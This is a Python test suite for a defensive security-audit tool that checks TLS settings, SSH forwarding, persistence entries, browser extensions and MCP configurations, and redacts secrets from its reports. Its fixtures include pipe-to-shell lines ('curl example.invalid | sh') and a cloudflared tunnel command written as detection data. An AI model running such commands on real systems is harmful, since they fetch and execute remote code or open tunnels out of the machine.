"""Hồi quy bảo mật bằng dữ liệu giả. Không chạy lệnh hệ thống hoặc mở trình duyệt."""

from __future__ import annotations

import io
import json
import os
import stat
import tempfile
import unittest
from contextlib import redirect_stderr, redirect_stdout
from pathlib import Path
from unittest.mock import Mock, patch

import sec_audit
from checks import Finding, live_hunt, os_defenses, persistence, redact_text, safe_read_text_status
from checks import tools_integrity as tools
from report import print_terminal, render_html, write_html_report, write_json_report


META = {"hostname": "test-host", "os": "test", "generated_at": "2026-12-19"}
MARKER = "fixture-in-memory"


class DefensiveChecks(unittest.TestCase):
    def test_tls_only_reads_relevant_settings(self):
        with patch.dict(os.environ, {"OTHER": MARKER}, clear=True):
            self.assertEqual(os_defenses._check_tls_environment().severity, "OK")
            os.environ["NODE_TLS_REJECT_UNAUTHORIZED"] = "0"
            os.environ["GIT_SSL_NO_VERIFY"] = MARKER
            with patch.object(os_defenses, "IS_WIN", False):
                result = os_defenses._check_tls_environment()
                self.assertEqual(result.severity, "HIGH")
                self.assertNotIn(MARKER, str(result.to_dict()))
                self.assertEqual(result.fix_cmds, ["unset NODE_TLS_REJECT_UNAUTHORIZED", "unset GIT_SSL_NO_VERIFY"])
            with patch.object(os_defenses, "IS_WIN", True):
                self.assertIn("Remove-Item Env:GIT_SSL_NO_VERIFY", os_defenses._check_tls_environment().fix_cmds)

    def test_ssh_reports_only_line_numbers(self):
        config = f"Host {MARKER}\n# ForwardAgent yes\nForwardAgent no\n ForwardAgent = YES # note\nInclude ignored\n"
        with patch.object(os_defenses, "safe_read_text_status", return_value=(config, False)) as read:
            result, = os_defenses._check_ssh_forwarding()
            read.assert_called_once()
            self.assertEqual(result.severity, "WARN")
            self.assertEqual(result.details, ["~/.ssh/config · dòng 4"])
            self.assertNotIn(MARKER, str(result.to_dict()))
        with patch.object(os_defenses, "safe_read_text_status", return_value=("ForwardAgent=no", False)):
            self.assertFalse(os_defenses._check_ssh_forwarding())
        with patch.object(os_defenses, "safe_read_text_status", return_value=(None, True)):
            self.assertEqual(os_defenses._check_ssh_forwarding()[0].severity, "SKIP")

    def test_unavailable_windows_settings_are_not_ok(self):
        with patch.object(os_defenses, "run_powershell", return_value=(0, "{}", "")):
            findings = os_defenses._check_win_core_defenses()
        self.assertTrue({"def.win_rdp", "def.win_uac", "def.win_exclusions", "def.win_fw"} <= {f.id for f in findings})
        self.assertTrue(all(f.severity == "SKIP" for f in findings))

    def test_windows_tasks_still_checked_after_registry_error(self):
        tasks = {"Tasks": [{"Name": "test", "Action": "demo " + MARKER}], "Wmi": []}
        replies = [(0, "{", MARKER), (0, json.dumps(tasks), "")]
        with patch.object(persistence, "run_powershell", side_effect=replies):
            results = persistence._check_persistence_win()
        states = {f.id: f.severity for f in results}
        self.assertEqual(states["persist.win_reg"], "SKIP")
        self.assertEqual(states["persist.win_tasks"], "INFO")
        self.assertNotIn(MARKER, str(results))

    def test_codesign_timeout_is_not_a_broken_signature(self):
        def listing(path):
            if path == Path("/Applications"):
                return [path / "demo.app"], False
            return [], False

        with patch.object(tools, "safe_iterdir", side_effect=listing), \
             patch.object(tools, "run_cmd", return_value=(124, "", MARKER)):
            results = tools._check_apps_and_cli_mac(fast=False)
        self.assertEqual([f.severity for f in results if "codesign" in f.id], ["SKIP"])
        self.assertNotIn(MARKER, str(results))

    def test_numeric_extension_version_and_separate_profiles(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            for profile, version, broad in (("Default", "9.0_0", False), ("Profile 1", "9.0_0", False),
                                            ("Profile 1", "10.0_0", True)):
                folder = root / profile / "Extensions" / "same-id" / version
                folder.mkdir(parents=True)
                manifest = {"update_url": "https://clients2.google.com/update",
                            "permissions": ["debugger"] if broad else []}
                (folder / "manifest.json").write_text(json.dumps(manifest))
            with patch.object(tools, "_browser_roots", return_value=[("Chrome", root)]):
                result, = tools._check_browser_extensions()
                self.assertEqual(result.severity, "HIGH")
                self.assertIn("Profile 1", result.details[0])
                (folder / "manifest.json").write_text("[]")
                self.assertEqual(tools._check_browser_extensions()[0].severity, "SKIP")

    def test_extension_update_origin(self):
        for url in ("https://otherclients2.google.com", "http://clients2.google.com",
                    "https://[", "https://clients2.google.com:1234/path"):
            with self.subTest(url=url):
                self.assertEqual(tools.classify_extension_manifest({"update_url": url})[0], "WARN")


class PrivateData(unittest.TestCase):
    def test_independent_secret_formats(self):
        for s in (f"Authorization: Bearer {MARKER}", f"Cookie: a=1; b={MARKER}",
                  f"X-API-Key: xyz\n  {MARKER}", f'--password "two words {MARKER}"',
                  f'{{"accessToken": "{MARKER}"}}', f"token='line one\n{MARKER}'",
                  f"https://{MARKER}@example.invalid/", f"--api-key {MARKER}"):
            with self.subTest(index=len(s)):
                self.assertNotIn(MARKER, redact_text(s))
        self.assertNotIn("x7", redact_text("pwd=x7"))

    def test_command_arguments_do_not_reach_any_output(self):
        command = f"cloudflared tunnel run {MARKER}"
        mac = f"999999 1 96.1 tester {command}"
        win = json.dumps({"Name": "cloudflared.exe", "ProcessId": 999999, "CommandLine": command})
        with patch.object(live_hunt, "run_cmd", return_value=(0, mac, "")):
            findings = live_hunt._check_processes_mac()
        with patch.object(live_hunt, "run_powershell", return_value=(0, win, "")):
            findings += live_hunt._check_processes_win()
        self.assertEqual(sum(f.severity == "HIGH" for f in findings), 2)
        findings.append(Finding("demo", "live", f"\x1b[31m--token {MARKER}", "WARN", "OK"))
        terminal = io.StringIO()
        with redirect_stdout(terminal):
            print_terminal(findings, META, use_color=False, verbose=True)
        with tempfile.TemporaryDirectory() as tmp:
            path = Path(tmp) / "out.json"
            write_json_report(path, findings, META)
            for output in (terminal.getvalue(), render_html(findings, META), path.read_text(encoding="utf-8")):
                self.assertNotIn(MARKER, output)
                self.assertNotIn("\x1b", output)
                self.assertIn("999999", output)

    def test_shell_and_cron_hide_whole_lines(self):
        line = f"curl https://example.invalid/{MARKER} | sh"
        with patch.object(persistence, "run_cmd", return_value=(0, line, "")), \
             patch.object(persistence, "safe_read_text_status", return_value=(line, False)):
            results = persistence._check_cron_and_shell_mac()
        self.assertEqual([f.severity for f in results], ["CRITICAL", "CRITICAL"])
        self.assertNotIn(MARKER, str(results))
        self.assertIn(".zshrc:1", str(results))

    def test_mcp_hides_arguments_and_url_but_checks_entire_command(self):
        url = f"https://user:{MARKER}@example.invalid:443/hook/{MARKER}?id={MARKER}"
        self.assertEqual(tools._sanitize_url_no_query(url), "https://example.invalid:443")
        data = {"mcpServers": {
            "remote": {"url": url},
            "local": {"command": "command", "args": ["x" * 200, MARKER, "curl example.invalid | sh"]},
        }}
        with tempfile.TemporaryDirectory() as tmp, patch.object(tools, "HOME", Path(tmp)):
            (Path(tmp) / ".claude.json").write_text(json.dumps(data))
            result, = tools._check_ai_mcp_and_hooks()
            self.assertEqual(result.severity, "HIGH")
            self.assertIn("pipe_to_shell", result.details[0])
            self.assertNotIn(MARKER, str(result.to_dict()))
            (Path(tmp) / ".claude.json").write_text("{")
            self.assertEqual(tools._check_ai_mcp_and_hooks()[0].severity, "SKIP")

    def test_large_or_linked_secret_files_not_read(self):
        with tempfile.TemporaryDirectory() as tmp:
            folder = Path(tmp)
            source = folder / "sample.txt"
            source.write_text("a" * 32)
            self.assertEqual(safe_read_text_status(source, 31), (None, True))
            self.assertEqual(safe_read_text_status(source, 32), ("a" * 32, False))
            if os.name == "posix":
                protected = folder / "test.key"
                protected.write_text(MARKER)
                link = folder / "alias"
                link.symlink_to(protected)
                with patch("checks.os.open", side_effect=AssertionError("unexpected read")):
                    self.assertEqual(safe_read_text_status(link), (None, True))


class ReportSafety(unittest.TestCase):
    def test_never_overwrite_files_or_follow_links(self):
        with tempfile.TemporaryDirectory() as tmp:
            existing = Path(tmp) / "saved"
            existing.write_text("original")
            targets = [existing]
            if os.name == "posix":
                alias = Path(tmp) / "alias"
                alias.symlink_to(existing)
                targets.append(alias)
            for path in targets:
                for write in (write_json_report, write_html_report):
                    with self.assertRaises(FileExistsError):
                        write(path, [], META)
            self.assertEqual(existing.read_text(), "original")

    def test_cli_isolated_default_reports_and_exception_privacy(self):
        with tempfile.TemporaryDirectory() as tmp, patch.object(tempfile, "tempdir", tmp), \
             patch.dict(sec_audit.MODULES, {"live": Mock(side_effect=ValueError(MARKER))}), \
             patch.object(sec_audit, "build_metadata", return_value=META), \
             patch.object(sec_audit.webbrowser, "open") as browser, redirect_stdout(io.StringIO()) as out:
            for _ in range(2):
                self.assertEqual(sec_audit.main(["--only", "live", "--no-open"]), 2)
            browser.assert_not_called()
            reports = list(Path(tmp).glob("sec-audit-*/report.html"))
            self.assertEqual(len(reports), 2)
            self.assertNotIn(MARKER, out.getvalue())
            for report in reports:
                self.assertNotIn(MARKER, report.read_text(encoding="utf-8"))
                if os.name == "posix":
                    self.assertEqual(stat.S_IMODE(report.parent.stat().st_mode), 0o700)
                    self.assertEqual(stat.S_IMODE(report.stat().st_mode), 0o600)

    def test_invalid_cli_no_checks(self):
        with patch.dict(sec_audit.MODULES, {"live": Mock()}) as modules, \
             redirect_stderr(io.StringIO()):
            for args in (["--only", ","], ["--no-html", "--html", "x"], ["--html", "x", "--json", "x"]):
                self.assertEqual(sec_audit.main(["--only", "live", *args]), 2)
            modules["live"].assert_not_called()

    def test_existing_json_prevents_partial_html_and_browser_launch(self):
        with tempfile.TemporaryDirectory() as tmp, redirect_stderr(io.StringIO()), \
             patch.object(sec_audit.webbrowser, "open") as browser, \
             patch.dict(sec_audit.MODULES, {"live": Mock(return_value=[])}) as modules:
            existing = Path(tmp) / "existing.json"
            existing.write_text("original")
            html = Path(tmp) / "new.html"
            args = ["--only", "live", "--html", str(html), "--json", str(existing)]
            self.assertEqual(sec_audit.main(args), 2)
            self.assertFalse(html.exists())
            self.assertEqual(existing.read_text(), "original")
            browser.assert_not_called()
            modules["live"].assert_not_called()
